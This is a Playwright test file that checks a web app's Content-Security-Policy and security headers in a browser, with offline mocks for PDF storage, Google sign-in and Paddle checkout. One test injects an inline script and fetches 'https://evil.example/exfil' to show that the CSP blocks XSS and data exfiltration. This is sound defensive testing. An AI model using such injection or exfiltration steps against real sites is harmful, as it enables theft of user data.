import { readFileSync } from 'node:fs';
import { resolve } from 'node:path';
import { fileURLToPath } from 'node:url';
import { test, expect } from '@playwright/test';
import {
  API_ORIGIN,
  INITIAL_FILE_1_ID,
  INITIAL_FILE_2_ID,
  createSyntheticJwt,
  createSyntheticPdfBuffer,
  installDashboardHarness,
} from './mockApi.js';

const ROOT = resolve(fileURLToPath(new URL('..', import.meta.url)));
const VERCEL_CONFIG = JSON.parse(readFileSync(resolve(ROOT, 'vercel.json'), 'utf8'));
const GLOBAL_HEADERS = VERCEL_CONFIG.headers.find((entry) => entry.source === '/(.*)')?.headers ?? [];

function buildLocalTestHeaders() {
  const headers = {};
  for (const { key, value } of GLOBAL_HEADERS) {
    if (key.toLowerCase() === 'content-security-policy') {
      // Keep every production CSP directive verbatim; only strip upgrade-insecure-requests
      // for local http://127.0.0.1 loopback and map the production API origin to Playwright's
      // build-time offline mock origin (API_ORIGIN).
      expect(value).toContain('upgrade-insecure-requests');
      headers[key] = value
        .replace(/;\s*upgrade-insecure-requests\b/i, '')
        .replace('https://api.clipinsights.org', API_ORIGIN);
    } else {
      headers[key] = value;
    }
  }
  return headers;
}

const LOCAL_SECURITY_HEADERS = buildLocalTestHeaders();
const PDF_BYTES = createSyntheticPdfBuffer(4096);
// Minimal valid WebAssembly binary module (magic + version) to verify 'wasm-unsafe-eval'
// without weakening JS eval() restrictions.
const MINIMAL_WASM_BYTES = [0x00, 0x61, 0x73, 0x6d, 0x01, 0x00, 0x00, 0x00];

async function installCspHeaderMiddleware(context, baseURL) {
  const allowedAppOrigin = new URL(baseURL).origin;
  const cspViolations = [];

  await context.addInitScript(() => {
    window.__cspViolations = [];
    document.addEventListener('securitypolicyviolation', (event) => {
      window.__cspViolations.push({
        directive: event.effectiveDirective || event.violatedDirective,
        blockedURI: event.blockedURI,
      });
    });
  });

  await context.route(`${allowedAppOrigin}/**`, async (route) => {
    const request = route.request();
    const url = new URL(request.url());
    if (url.pathname.startsWith('/_vercel/insights/')) {
      return route.fulfill({
        status: 200,
        contentType: 'application/javascript; charset=utf-8',
        headers: LOCAL_SECURITY_HEADERS,
        body: '',
      });
    }
    const response = await route.fetch();
    const mergedHeaders = { ...response.headers(), ...LOCAL_SECURITY_HEADERS };
    return route.fulfill({ response, headers: mergedHeaders });
  });

  return {
    async readViolations(page) {
      const recorded = await page.evaluate(() => window.__cspViolations || []);
      cspViolations.push(...recorded);
      await page.evaluate(() => {
        window.__cspViolations = [];
      });
      return recorded;
    },
    allViolations: cspViolations,
  };
}

test.describe('Real browser CSP and security headers verification', () => {
  test('renders Dashboard, PDF.js worker canvas from Backblaze B2, WASM compilation, and S3 iframe fallback with zero CSP violations', async ({
    context,
    page,
    baseURL,
  }) => {
    const b2PdfUrl = `https://f000.backblazeb2.com/file/clipinsights-docs/${INITIAL_FILE_1_ID}.pdf`;
    const s3FallbackPdfUrl = `https://clipinsights-bucket.s3.amazonaws.com/${INITIAL_FILE_2_ID}.pdf`;

    const harness = await installDashboardHarness(context, page, { baseURL });
    harness.state.files[0].path = b2PdfUrl;
    harness.state.files[1].path = s3FallbackPdfUrl;

    // Intercept realistic storage origins offline (registered after harness so Playwright runs LIFO).
    await context.route(b2PdfUrl, (route) => {
      const origin = route.request().headers().origin || new URL(baseURL).origin;
      return route.fulfill({
        status: 200,
        contentType: 'application/pdf',
        headers: {
          'Access-Control-Allow-Origin': origin,
          'Access-Control-Allow-Methods': 'GET, HEAD, OPTIONS',
        },
        body: PDF_BYTES,
      });
    });

    await context.route(s3FallbackPdfUrl, (route) => {
      // Simulate an S3 PDF fetch failing CORS so PdfReader falls back to the basic iframe viewer.
      if (route.request().resourceType() === 'document') {
        return route.fulfill({
          status: 200,
          contentType: 'text/html; charset=utf-8',
          body: '<!doctype html><html><body><p>Basic PDF Frame</p></body></html>',
        });
      }
      return route.abort('failed');
    });

    const csp = await installCspHeaderMiddleware(context, baseURL);

    const response = await page.goto('/');
    expect(response?.headers()['content-security-policy']).toContain("'wasm-unsafe-eval'");
    expect(response?.headers()['strict-transport-security']).toBe('max-age=63072000');
    expect(response?.headers()['x-frame-options']).toBe('DENY');

    await expect(page.getByRole('heading', { level: 1 })).toContainText('Ada');

    // Open Backblaze B2 PDF in PdfReader (real pdfjs-dist worker + canvas).
    await page
      .getByRole('navigation', { name: 'Workspace navigation' })
      .getByRole('link', { name: /All files/ })
      .click();
    const table = page.getByRole('table', { name: 'All files' });
    await table.getByRole('link', { name: 'lecture-notes', exact: true }).click();
    const previewPane = page.getByRole('complementary', { name: 'lecture-notes' });
    await expect(previewPane.locator('canvas[aria-label="Page 1"]')).toBeVisible();

    // Verify WebAssembly instantiation (used by pdfjs-dist jbig2/openjpeg/qcms decoders) is allowed
    // under 'wasm-unsafe-eval', while JS eval() remains blocked.
    const wasmAndEval = await page.evaluate(async (bytes) => {
      const wasmOk = await WebAssembly.instantiate(new Uint8Array(bytes))
        .then(() => true)
        .catch(() => false);
      let evalBlocked = false;
      try {
        eval('1 + 1');
      } catch {
        evalBlocked = true;
      }
      return { wasmOk, evalBlocked };
    }, MINIMAL_WASM_BYTES);
    expect(wasmAndEval.wasmOk).toBe(true);
    expect(wasmAndEval.evalBlocked).toBe(true);

    // Clear the intentional eval violation we just proved was blocked before checking app journeys.
    const probeViolations = await csp.readViolations(page);
    expect(probeViolations.some((v) => v.directive.startsWith('script-src'))).toBe(true);

    // Open S3 PDF without CORS -> falls back cleanly to basic iframe viewer allowed by frame-src.
    await table.getByRole('link', { name: 'unfiled-summary', exact: true }).click();
    const fallbackPane = page.getByRole('complementary', { name: 'unfiled-summary' });
    await expect(fallbackPane.getByText('Showing the basic viewer')).toBeVisible();
    await expect(fallbackPane.locator('iframe[title="Preview of unfiled-summary.pdf"]')).toBeVisible();

    expect(await csp.readViolations(page)).toEqual([]);
    // Ignore the intentional fetch failure console message caused by the S3 CORS fallback test.
    const nonFallbackConsoleErrors = harness.consoleErrors.filter(
      (msg) => !msg.includes('CORS policy') && !msg.includes('ERR_FAILED')
    );
    expect(nonFallbackConsoleErrors).toEqual([]);
    expect(harness.pageErrors).toEqual([]);
    expect(harness.unexpectedRequests).toEqual([]);
  });

  test('loads Google sign-in button and Paddle checkout overlay offline under real CSP with zero violations', async ({
    context,
    page,
    baseURL,
  }) => {
    const allowedAppOrigin = new URL(baseURL).origin;

    // Block all real network traffic and serve realistic offline mocks for Google, Paddle, and API.
    const unexpected = [];
    const pageErrors = [];
    page.on('pageerror', (err) => pageErrors.push(err.message));

    await context.route('**/*', async (route) => {
      const url = new URL(route.request().url());
      if (url.origin === allowedAppOrigin || url.protocol === 'data:' || url.protocol === 'blob:') {
        return route.continue();
      }
      if (url.origin === 'https://accounts.google.com') {
        if (url.pathname === '/gsi/client') {
          return route.fulfill({
            status: 200,
            contentType: 'application/javascript; charset=utf-8',
            body: `
              window.google = {
                accounts: {
                  id: {
                    initialize() {},
                    renderButton(parent) {
                      const link = document.createElement('link');
                      link.rel = 'stylesheet';
                      link.href = 'https://accounts.google.com/gsi/style';
                      document.head.appendChild(link);
                      const iframe = document.createElement('iframe');
                      iframe.title = 'Sign in with Google Button';
                      iframe.src = 'https://accounts.google.com/gsi/button';
                      parent.appendChild(iframe);
                    },
                    cancel() {},
                  },
                },
              };
            `,
          });
        }
        if (url.pathname === '/gsi/style') {
          return route.fulfill({ status: 200, contentType: 'text/css', body: '.gsi-btn { display: block; }' });
        }
        if (url.pathname === '/gsi/button') {
          return route.fulfill({
            status: 200,
            contentType: 'text/html',
            body: '<!doctype html><button>Google</button>',
          });
        }
      }
      if (url.origin === 'https://cdn.paddle.com') {
        if (url.pathname === '/paddle/v2/paddle.js') {
          return route.fulfill({
            status: 200,
            contentType: 'application/javascript; charset=utf-8',
            body: `
              window.Paddle = {
                Environment: { set() {} },
                Initialize() {},
                Checkout: {
                  open() {
                    const link = document.createElement('link');
                    link.rel = 'stylesheet';
                    link.href = 'https://cdn.paddle.com/paddle/v2/paddle.css';
                    document.head.appendChild(link);
                    fetch('https://checkout-service.paddle.com/v1/ping').catch(() => {});
                    const iframe = document.createElement('iframe');
                    iframe.title = 'Paddle Checkout Overlay';
                    iframe.src = 'https://buy.paddle.com/checkout';
                    document.body.appendChild(iframe);
                  },
                },
              };
            `,
          });
        }
        if (url.pathname === '/paddle/v2/paddle.css') {
          return route.fulfill({ status: 200, contentType: 'text/css', body: '.paddle-frame { border: 0; }' });
        }
      }
      if (url.origin === 'https://checkout-service.paddle.com') {
        return route.fulfill({
          status: 200,
          contentType: 'application/json',
          headers: { 'Access-Control-Allow-Origin': allowedAppOrigin },
          body: '{"ok":true}',
        });
      }
      if (url.origin === 'https://buy.paddle.com') {
        return route.fulfill({ status: 200, contentType: 'text/html', body: '<!doctype html><div>Checkout</div>' });
      }
      if (url.origin === API_ORIGIN) {
        const cors = {
          'Access-Control-Allow-Origin': allowedAppOrigin,
          'Access-Control-Allow-Headers': 'Authorization, Content-Type',
          'Access-Control-Allow-Methods': 'GET, POST, OPTIONS',
        };
        if (route.request().method() === 'OPTIONS') return route.fulfill({ status: 204, headers: cors, body: '' });
        if (url.pathname === '/api/account/refresh-token/') {
          return route.fulfill({
            status: 200,
            contentType: 'application/json',
            headers: cors,
            body: JSON.stringify({ access: createSyntheticJwt() }),
          });
        }
        if (url.pathname === '/api/account/profile/') {
          return route.fulfill({
            status: 200,
            contentType: 'application/json',
            headers: cors,
            body: JSON.stringify({
              id: '00000000-0000-4000-8000-0000000000a1',
              email: 'e2e@example.test',
              name: 'Ada',
            }),
          });
        }
        if (url.pathname === '/api/plans/') {
          return route.fulfill({
            status: 200,
            contentType: 'application/json',
            headers: cors,
            body: JSON.stringify({
              plans: [
                {
                  slug: 'free',
                  name: 'Free',
                  description: 'Free',
                  monthly_price_usd: 0,
                  daily_summaries: 5,
                  daily_chat_messages: 15,
                  max_chat_query_chars: 1000,
                  transcript_token_budget: 8000,
                  storage_limit_mb: 100,
                  max_file_size_mb: 10,
                  max_note_chars: 1000,
                  max_notes_per_video: 100,
                  max_screenshots_per_video: 40,
                  cloud_sync: false,
                },
                {
                  slug: 'pro',
                  name: 'Pro',
                  description: 'Pro',
                  monthly_price_usd: 5,
                  daily_summaries: 25,
                  daily_chat_messages: 100,
                  max_chat_query_chars: 2000,
                  transcript_token_budget: 16000,
                  storage_limit_mb: 1024,
                  max_file_size_mb: 25,
                  max_note_chars: 5000,
                  max_notes_per_video: 300,
                  max_screenshots_per_video: 100,
                  cloud_sync: true,
                },
              ],
            }),
          });
        }
        if (url.pathname === '/api/plans/me/') {
          return route.fulfill({
            status: 200,
            contentType: 'application/json',
            headers: cors,
            body: JSON.stringify({
              plan: {
                slug: 'free',
                name: 'Free',
                description: 'Free',
                monthly_price_usd: 0,
                daily_summaries: 5,
                daily_chat_messages: 15,
                max_chat_query_chars: 1000,
                transcript_token_budget: 8000,
                storage_limit_mb: 100,
                max_file_size_mb: 10,
                max_note_chars: 1000,
                max_notes_per_video: 100,
                max_screenshots_per_video: 40,
                cloud_sync: false,
              },
              usage: {
                summary: { used: 0, limit: 5, remaining: 5, resets_at: null },
                chat: { used: 0, limit: 15, remaining: 15, resets_at: null },
              },
            }),
          });
        }
        if (url.pathname === '/api/userspace/storage-info/' || url.pathname === '/api/files/storage-info/') {
          return route.fulfill({
            status: 200,
            contentType: 'application/json',
            headers: cors,
            body: JSON.stringify({ message: 'success', allowed_space: 104857600, used_space: 0 }),
          });
        }
        if (url.pathname === '/api/userspace/files/' || url.pathname === '/api/files/files/') {
          return route.fulfill({
            status: 200,
            contentType: 'application/json',
            headers: cors,
            body: JSON.stringify({ files: [] }),
          });
        }
        if (url.pathname === '/api/userspace/folders/' || url.pathname === '/api/files/folders/') {
          return route.fulfill({
            status: 200,
            contentType: 'application/json',
            headers: cors,
            body: JSON.stringify([]),
          });
        }
        if (url.pathname === '/api/billing/catalog/') {
          return route.fulfill({
            status: 200,
            contentType: 'application/json',
            headers: cors,
            body: JSON.stringify({
              catalog: [
                {
                  plan_slug: 'pro',
                  monthly_price_usd: 5,
                  annual_price_usd: 50,
                  paddle_price_id_monthly: 'pri_m',
                  paddle_price_id_annual: 'pri_a',
                },
              ],
            }),
          });
        }
        if (url.pathname === '/api/billing/subscription/') {
          return route.fulfill({
            status: 200,
            contentType: 'application/json',
            headers: cors,
            body: JSON.stringify({ subscription: null, checkout_pending: false }),
          });
        }
        if (url.pathname === '/api/billing/checkout/') {
          return route.fulfill({
            status: 200,
            contentType: 'application/json',
            headers: cors,
            body: JSON.stringify({
              checkout_id: '00000000-0000-4000-8000-0000000000c1',
              user_id: '00000000-0000-4000-8000-0000000000a1',
              environment: 'sandbox',
              client_token: 'test_token',
              price_id: 'pri_a',
              email: 'e2e@example.test',
            }),
          });
        }
      }
      unexpected.push(`${route.request().method()} ${route.request().url()}`);
      return route.abort('blockedbyclient');
    });

    // Register CSP header middleware last so Playwright's LIFO routing intercepts allowedAppOrigin first.
    const csp = await installCspHeaderMiddleware(context, baseURL);

    // 1. Google Sign-In flow on /login
    const loginResp = await page.goto('/login');
    expect(loginResp?.headers()['content-security-policy']).toContain("'wasm-unsafe-eval'");
    await expect(page.locator('iframe[title="Sign in with Google Button"]')).toBeVisible();
    expect(await csp.readViolations(page)).toEqual([]);

    // 2. Paddle checkout flow on /pricing?plan=pro&billing=annual
    await page.evaluate((token) => localStorage.setItem('refresh', token), createSyntheticJwt());
    await page.goto('/pricing?plan=pro&billing=annual');
    await page.getByRole('button', { name: 'Continue to checkout' }).click();
    await expect(page.locator('iframe[title="Paddle Checkout Overlay"]')).toBeVisible();
    expect(await csp.readViolations(page)).toEqual([]);

    // 3. Verify Chromium actively enforces CSP against untrusted inline scripts and external origins
    await page.evaluate(() => {
      const s = document.createElement('script');
      s.textContent = 'window.__xssInjected = true;';
      document.head.appendChild(s);
    });
    const fetchBlocked = await page.evaluate(async () => {
      try {
        await fetch('https://evil.example/exfil');
        return false;
      } catch {
        return true;
      }
    });
    expect(fetchBlocked).toBe(true);
    expect(await page.evaluate(() => Boolean(window.__xssInjected))).toBe(false);

    const violations = await csp.readViolations(page);
    expect(violations.some((v) => v.directive.startsWith('script-src'))).toBe(true);
    expect(violations.some((v) => v.directive.startsWith('connect-src'))).toBe(true);
    expect(pageErrors).toEqual([]);
    expect(unexpected).toEqual([]);
  });
});
